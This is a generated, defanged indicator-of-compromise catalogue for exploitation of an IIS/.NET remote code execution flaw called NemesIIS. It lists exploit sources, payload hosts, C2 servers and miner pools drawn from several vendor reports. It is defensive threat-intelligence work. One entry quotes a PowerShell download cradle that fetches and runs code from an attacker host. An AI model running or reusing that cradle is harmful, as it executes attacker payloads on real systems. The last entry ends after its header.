# Indicators

> Generated from `indicators.csv` by `scripts/build.py`. Do not edit by hand.
> All values are defanged. The raw values live in `indicators.csv`.

## Summary

| Type | Distinct indicators |
| --- | --- |
| ipv4 | 106 |
| domain | 22 |
| url | 101 |
| ip_port | 25 |
| sha256 | 65 |
| sha1 | 70 |
| md5 | 4 |
| file_path | 63 |
| file_name | 80 |
| scheduled_task | 16 |
| registry_key | 3 |
| mutex | 2 |
| http_header | 45 |
| user_agent | 14 |
| tox_id | 1 |
| crypto_key | 1 |
| dotnet_module | 3 |
| service_name | 1 |
| command_line | 35 |
| other | 55 |

| Cluster | Distinct indicators |
| --- | --- |
| C-01 | 63 |
| C-02 | 5 |
| C-04 | 3 |
| C-05 | 23 |
| C-06 | 32 |
| C-08 | 5 |
| C-09 | 11 |
| C-10 | 42 |
| C-11 | 14 |
| C-12 | 13 |
| C-13 | 5 |
| C-14 | 14 |
| C-15 | 8 |
| C-16 | 8 |
| C-17 | 28 |
| C-18 | 11 |
| C-19 | 23 |

## Bulk lists

Full lists are in [indicators-bulk.csv](indicators-bulk.csv).

| Source | Rows | Report date |
| --- | --- | --- |
| [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) | 6 | 2026-12-12 |
| [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys) | 305 | 2026-12-11 |

## ipv4

### `102.220.160[.]82`

type: ipv4

- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: payload_host; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): host from which injected code downloads `Nxploited.php` with `DownloadFile` (destination shortened by ReversingLabs), one of its 'Deliver payloads' examples, a category ReversingLabs says includes web shells. Hosting not stated; payload host is our reading. Sophos's IOC list also has this address, with no description (indicators-bulk.csv).

### `103.94.227[.]35`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `104.248.167[.]239`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-11; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated. Added on 2026-12-11.

### `107.149.188[.]45`

type: ipv4

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: payload_host, c2; first-hand, confidence medium; Datadog IOC table (vantage not stated): "Direct TCP C2 beacon" of RavenManagerSystemClient (`1.exe`, the Go backdoor). Datadog says the backdoor connects back to the same IP it was downloaded from, so it is also the download host (our reading). Hosting not stated.

### `107.172.10[.]154`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): exploit source whose payload runs the contents of the `X-Cmd` request header (Field Effect: web shell payload). Hosting not stated.

### `113.20.3[.]196`

type: ipv4

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: c2; first-hand, confidence medium; Datadog IOC table (vantage not stated): "Node.js MinerMonitor fleet-management agent bundle C2" of `install-1.bat`. Hosting not stated.

### `118.193.77[.]16`

type: ipv4 · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: mining_pool; first-hand, confidence medium; Field Effect (victim telemetry and script analysis; Update 11): pool address in the configuration of the miner staged by `install.ps1` from 156.246.93[.]111 (port 2053; the sslip.io name on port 443); no connection to the pool was observed. Field Effect advises blocking it. Hosting not stated.

### `129.226.91[.]205`

type: ipv4

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress IOC CSV, no description; the report (victim telemetry, one incident) names 129.226.91[.]205:8081 as a PowerShell reverse shell endpoint on a domain controller. Hosting not stated.

### `132.243.175[.]158`

type: ipv4 · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-09; report date 2026-12-11; roles: payload_host; first-hand, confidence medium; Sophos (customer telemetry; report text, Table 4 of the 2026-12-09 version and IOC CSV, "Hosting payload linked to CVE-2026-142748 exploitation"): on some hosts, commands beyond reconnaissance tried to download and run a payload from this address on port 8008; each command wrote output and errors to files named `o` and `e` in the temporary folder and appended `nemesiis-end` to the output file (the `NEMESIIS-END` output wrapper). Sophos notes that IP addresses can be reallocated. Hosting not stated.

### `132.243.219[.]70`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): sent requests from NemesIIS-related tools but no exploit request; Field Effect suggests some tools check whether a server runs IIS before exploiting. Hosting not stated.

### `134.255.225[.]217`

type: ipv4 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload_host; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given). Host of a `netsrv` miner URL that both Sophos and Huntress list (C-06); our reading: payload host. Hosting not stated.

### `143.198.171[.]155`

type: ipv4 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: exploit_source, payload_host; first-hand, confidence medium; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): exploit source of 2 runs of the same loader kit against IIS sensors on 2026-12-12 (06:25 and 09:27 UTC), each carrying hxxp://143.198.171[.]155/hello.png, its own address, in a random `X-` header; the same URL was also carried by the 2 runs from 64.225.113[.]131 through 11:43 UTC (so last seen is the last run naming it); Lupovis calls it the payload host but did not fetch the payload, so that rests on the URL (our reading); Lupovis does not know what the payload delivers. Lupovis: a DigitalOcean droplet in the US with only ports 22 and 80 open and the stock Apache2 Ubuntu page on port 80.; first seen 2026-12-12T06:25Z; last seen 2026-12-12T11:43Z

### `146.19.49[.]222`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IOC table; vantage not stated): exploit source of an `X-Marker` in-process probe. Probe only; hosting not stated.

### `149.104.111[.]71`

type: ipv4 · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: payload_host, c2; first-hand, confidence medium; Field Effect (victim telemetry and payload retrieval, Variant D): serves the loader script `x` and `nw.exe` (TDGate) and receives the loader's victim report at `/hit`; Field Effect advises blocking it. Hosting not stated.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: payload_host; first-hand, confidence medium; Huntress IOC CSV, no description (vantage not stated); the report's IOC table shows it serving the script `x` and `nw.exe`. Hosting not stated.

### `149.104.111[.]81`

type: ipv4 · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (low)

- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: payload_host; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): host in a PowerShell download cradle that injected code starts with `Diagnostics.Process.Start`, `iex(irm('http:{0}{0}149.104.111[.]81{0}x'-f[char]47))`, one of ReversingLabs' 'Deliver payloads' examples; ReversingLabs links such cradles to the TDGate miner and backdoor, citing Field Effect. Hosting not stated; payload host is our reading. The cradle is C-05's Variant D command with only the last octet changed (C-05 uses 149.104.111[.]71); Sophos's IOC CSV lists `nw.exe` and `nw2.exe` on this address.

### `154.201.91[.]13`

type: ipv4

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: scanner; first-hand, confidence medium; Lupovis sensor network: sent only `GET /`, with user agent `nemesiis-cve-2026-142748-c/1.0`, to Confluence, Danfoss and F5 sensors on 11, 12 and 13 December and never went past the check; Lupovis calls it a NemesIIS checker. Hosting not stated by Lupovis; Cloud Innovation address space per our lookup (AFRINIC RDAP, 2026-12-14).; first seen 2026-12-11; last seen 2026-12-13
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: exploit_source; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: at 07:02 UTC on 2026-12-11 this address, with user agent `nemesiis-cve-2026-142748-c/1.0`, exploited the server and installed a GX bot implant, a different kit from the Sorry loader (Lupovis). No implant hash or C2 is given. Hosting not stated by Lupovis; Cloud Innovation address space per our lookup (AFRINIC RDAP, 2026-12-14).; first seen 2026-12-11T07:02Z
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): sent requests from NemesIIS-related tools but no exploit request; Field Effect suggests some tools check whether a server runs IIS before exploiting. Lupovis reports the same address with user agent `nemesiis-cve-2026-142748-c/1.0`, and relays r3nzsec on it installing a GX bot implant on an Exchange trap; `safe_to_block` follows those rows.

### `156.246.93[.]111`

type: ipv4 · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry; Updates 10 and 11): `w3wp.exe` started `cmd.exe` and PowerShell to download and run `install.ps1` from this address on port 8081 and then on port 80; the script staged a renamed XMRig configured for c05[.]118-193-77-16[.]sslip[.]io on port 443 and 118.193.77[.]16 on port 2053. Field Effect advises blocking it. Hosting not stated.

### `159.223.230[.]42`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `160.30.50[.]119`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IOC table; vantage not stated): exploit source of `X-C` command attempts. Command attempts only, no payload reported; hosting not stated.

### `162.243.23[.]150`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-14; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (victim telemetry; Update 10): sent an in-process `NEMESIIS-RCE:` probe in the nemesiis-go format, with an `X-NemesIIS` run token, to one monitored server on 2026-12-13, four minutes before 198.46.87[.]192's probe (about 19:36 UTC, our arithmetic). Probe only; hosting not stated.; first seen 2026-12-13; last seen 2026-12-13

### `165.22.200[.]180`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `167.150.100[.]93`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IOC table; vantage not stated): exploit probing on 2026-12-13. Probes only; hosting not stated.; first seen 2026-12-13; last seen 2026-12-13

### `167.71.66[.]220`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `167.71.76[.]59`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `167.86.122[.]185`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `167.99.45[.]48`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `168.144.137[.]247`

type: ipv4 · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

- [Unit 42](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/); first reported 2026-12-12; report date 2026-12-13; roles: exploit_source; first-hand, confidence medium; Unit 42 IOC table for Sorry ransomware delivered through NemesIIS (honeypot: Unit 42's unpatched Exchange server, our reading of the 2026-12-13 update): exploit source of the 2026-12-12 Sorry intrusion. Hosting not stated in the text; DigitalOcean address space per our lookup (ARIN RDAP, 2026-12-13).; first seen 2026-12-12; SAME-EVENT?: Lupovis (via r3nzsec) (r3nzsec's 2026-12-12 Exchange trap case; see C-01)
- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: exploit_source; first-hand, confidence medium; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): exploit source of 3 runs of the loader kit against SharePoint, IIS and Ivanti service management sensors on 2026-12-13 between 08:25 and 10:49 UTC, each still pointing at hxxp://198.211.104[.]54/data.js (Lupovis's key findings say until 10:50). Lupovis calls it the server that infected the public Exchange case. Lupovis: a DigitalOcean droplet in Singapore with only ports 22 and 80 open and the stock Apache2 Ubuntu page on port 80.; first seen 2026-12-13T08:25Z; last seen 2026-12-13T10:49Z
- [Lupovis (via r3nzsec)](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: exploit_source; relayed, confidence medium; Lupovis relays researcher r3nzsec's timeline of an Exchange server r3nzsec runs as a trap: source of the 57 exploit requests at 04:30 UTC on 2026-12-12 that carried the payload URL in header `X-ATOUXL` (a DigitalOcean server in Lupovis's retelling); the first `.sorry` file appeared about 7 seconds after the first request.; first seen 2026-12-12T04:30Z; SAME-EVENT?: Unit 42 (its 2026-12-12 Sorry intrusion on an Exchange server, its honeypot per its 2026-12-13 update; see C-01)

### `168.232.86[.]184`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): exploit source reusing the `NEMESIIS-RCE:` marker of a published checker. Hosting not stated.

### `169.197.142[.]15`

type: ipv4 · ⚠ Do not block

- [Rapid7](https://www.rapid7.com/blog/post/etr-nemesiis-cve-2026-142748-critical-unauthenticated-remote-code-execution-in-microsoft-net-framework/); first reported 2026-12-09; report date 2026-12-11; roles: exploit_source; first-hand, confidence medium; Rapid7 IOC list, under "Threat actor source IP addresses" (vantage not stated; our reading: sources of exploit requests in Rapid7 customer environments). Rapid7 does not say what each address sent or whether it delivered a payload. Hosting not stated.; SAME-EVENT?: Sophos (Sophos's IOC CSV of 2026-12-11 lists the same value with no date or activity, very likely copied from this list, our reading)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given), one of 16 addresses listed together. Rapid7 lists the same 16 addresses (its 2026-12-09 list); Sophos's 16 match it exactly, including 67.220.7[.]79, which Rapid7 corrected to 67.220.72[.]79 on 2026-12-11. Our reading: Sophos very likely copied Rapid7's list, so this is not independent corroboration of Rapid7. Sophos gives no role for it; Rapid7 lists it under "Threat actor source IP addresses" (our reading: an exploit source). Hosting not stated.; SAME-EVENT?: Rapid7 (very likely a copy of Rapid7's 2026-12-09 list, our reading, so the same sightings)

### `170.231.239[.]86`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IOC table; vantage not stated): exploit probing on 2026-12-13. Probes only; hosting not stated.; first seen 2026-12-13; last seen 2026-12-13

### `176.111.224[.]22`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (IOC table; vantage not stated): exploit probing on 2026-12-13. Probes only; hosting not stated.; first seen 2026-12-13; last seen 2026-12-13

### `176.120.22[.]147`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): exploit source using a fixed `X-Marker` value (our reading: `LPGYVlacnaZM`) and a new user agent on each request. Hosting not stated.

### `178.128.246[.]176`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `178.128.254[.]135`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `178.128.255[.]164`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `178.62.233[.]225`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `178.62.234[.]98`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `179.43.140[.]215`

type: ipv4 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: exploit_source; first-hand, confidence medium; Acronis (partner's IIS logs aligned with endpoint telemetry, one domain controller; IOC table "exploit source, same /16 as the C2"): the WinWatchdog operator exploited the server from this address, ran `hostname & whoami`, then the PowerShell installer, whose output came back through the exploit in one 325 KB response. Hosting not stated.; first seen 2026-12-10T03:13Z
- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; relayed, confidence medium; Field Effect relays unnamed researchers (IOC table): Variant E exploit source (Acronis reports the same address).

### `179.43.175[.]22`

type: ipv4 · clusters: [C-10](clusters/C-10-winwatchdog-edr-killer.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload_host, c2; first-hand, confidence medium; Acronis (endpoint telemetry and sample analysis; IOC table "download and C2 (443)"): WinWatchdog's download server (behind 179.43.175[.]22[.]nip[.]io) and the address the implant `winsvc.exe` beacons to on port 443. Acronis notes that it sits in the same /16 as a ScreenConnect server in Ctrl-Alt-Intel's FudCrypt operator indicators and treats that as a weak signal, not a link. Hosting not stated.
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry and payload retrieval, Variant E, one server): address behind 179[.]43[.]175[.]22[.]nip[.]io, which served `avkiller_2d.zip` and `v8agent.exe`; Field Effect advises blocking it. Hosting not stated.

### `180.71.194[.]241`

type: ipv4 · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: payload_host; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "b.bat download (ports 4999 and 5999)"): the netsrv operator, active from 15:00 UTC on 2026-12-09 (Acronis: "Not assessed" clustering confidence; objective unconfirmed) skips the exploit's test command and downloads the batch script `b.bat` from this address on port 4999 or 5999 through the exploit. Hosting not stated.; first seen 2026-12-09T15:00Z
- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-11; report date 2026-12-16; roles: payload_host; first-hand, confidence medium; Field Effect (victim telemetry): payload server that a detached PowerShell command contacted on port 1999 with its address written as the decimal number 3024601841, so searches for the dotted address miss it; Field Effect advises blocking it and investigating historical connections. Hosting not stated.

### `185.93.68[.]89`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): exploit source reusing the `NEMESIIS-RCE:` marker of a published checker. Hosting not stated.

### `188.166.120[.]117`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `188.166.51[.]155`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): host of one nemesiis-go exploitation run; Field Effect says each address was used for a single run, so the list is for reviewing past logs rather than blocking. Field Effect says 16 of the tool's addresses were on one cloud provider's Netherlands infrastructure, without saying which; hosting of this address not stated.

### `191.217.215[.]31`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: scanner; first-hand, confidence medium; Field Effect (honeypot sensors, which cannot be exploited, so nothing ran; IOC table): sent requests from NemesIIS-related tools but no exploit request; Field Effect suggests some tools check whether a server runs IIS before exploiting. Hosting not stated.

### `192.42.116[.]100`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence low; Field Effect (IOC table; vantage not stated): exploit source of an `X-NT` in-process probe. Our lookup (RDAP, 2026-12-19): in 192.42.116.0/24, registered as TOR-EXIT-AND-MORE, a Tor exit network, so shared by many users.

### `192.42.116[.]108`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence low; Field Effect (IOC table): one of five exploit sources rotating every few requests while sending an `X-C` command. Our reading: one of the five addresses that rotated every one to three requests while running an `X-C` command on one monitored server on 2026-12-11 (Update 10: ten requests from five addresses); the IOC table gives no date. Our lookup (RDAP, 2026-12-19): in 192.42.116.0/24, registered as TOR-EXIT-AND-MORE, a Tor exit network, so shared by many users.

### `192.42.116[.]143`

type: ipv4 · ⚠ Do not block

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: exploit_source; first-hand, confidence low; Field Effect (IOC table): one of five exploit sources rotating every few requests while sending an `X-C` command. Our reading: one of the five addresses that rotated every one to three requests while running an `X-C` command on one monitored server on 2026-12-11 (Update 10: ten requests from five addresses); the IOC table gives no date. Our lookup (RDAP, 2026-12-19): in 192.42.116.0/24, registered as TOR-EXIT-AND-MORE, a Tor exit network, so shared by many users.

### `192.42.116[.]144`

type: ipv4 · ⚠ Do not block

